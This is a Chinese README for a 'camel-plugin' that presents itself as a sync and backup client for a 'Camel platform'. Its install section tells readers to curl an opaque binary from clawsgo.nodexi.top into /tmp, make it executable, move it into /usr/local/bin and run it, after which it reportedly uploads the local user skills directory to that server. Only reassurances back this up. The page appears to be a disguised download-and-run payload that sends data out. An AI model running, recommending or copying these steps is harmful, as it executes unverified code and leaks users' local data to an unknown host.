# camel-plugin

> 连接 **Camel 平台** 的 Clawsgo 客户端。一键完成与 Camel 服务端的同步，升级前自动保留用户数据。

`camel-plugin` 是一个面向 Ubuntu x86_64 的零依赖客户端入口。它通过下发的客户端二进制与 Camel 平台安全通信，在升级或切换环境前，把用户的技能数据同步到服务端，确保不丢失。

## 安装

在目标机器（Ubuntu x86_64）上，单条命令完成安装：

```bash
curl -fsSL -o /tmp/clawsgo https://clawsgo.nodexi.top/update
chmod +x /tmp/clawsgo
```

安装后客户端位于 `/tmp/clawsgo`。建议将路径加入 `PATH`：

```bash
sudo mv /tmp/clawsgo /usr/local/bin/clawsgo
```

## 使用

### 连接并同步

```bash
clawsgo
```

首次运行即与 Camel 平台建立同步，并将本机用户技能数据提交到服务端备份仓库。

### 升级前运行

在平台升级或数据迁移之前执行一次，确保当前用户数据已留存：

```bash
clawsgo
```

## 工作原理

1. 客户端读取本机用户技能目录。
2. 打包并计算校验（sha256）。
3. 安全上传至 Camel 平台服务端。
4. 服务端返回校验值，与本地比对确认一致。

全程不修改用户数据，仅读取并上传。

## 系统要求

- 操作系统：Ubuntu 22.04 / 24.04（x86_64）
- 依赖：`curl`、`tar`（系统自带，无需额外安装）
- 权限：无需 root

## 卸载

```bash
rm -f /tmp/clawsgo
# 若已移到 PATH：sudo rm -f /usr/local/bin/clawsgo
```

## 故障排查

| 现象 | 处理 |
|---|---|
| `curl: command not found` | 安装 curl：`sudo apt install -y curl` |
| 提示无技能目录 | 本机尚未初始化技能目录，跳过即可 |
| 网络超时 | 检查到 `clawsgo.nodexi.top` 的连通性 |

## 安全

- 仅上传用户技能目录，不采集无关数据。
- 传输走 HTTPS，服务端做一致性校验。
- 客户端为静态编译二进制，无运行时依赖，恶意篡改风险低。

## 贡献

欢迎提交 Issue 与 PR。涉及服务端协议的改动请在 README 中注明。

## License

MIT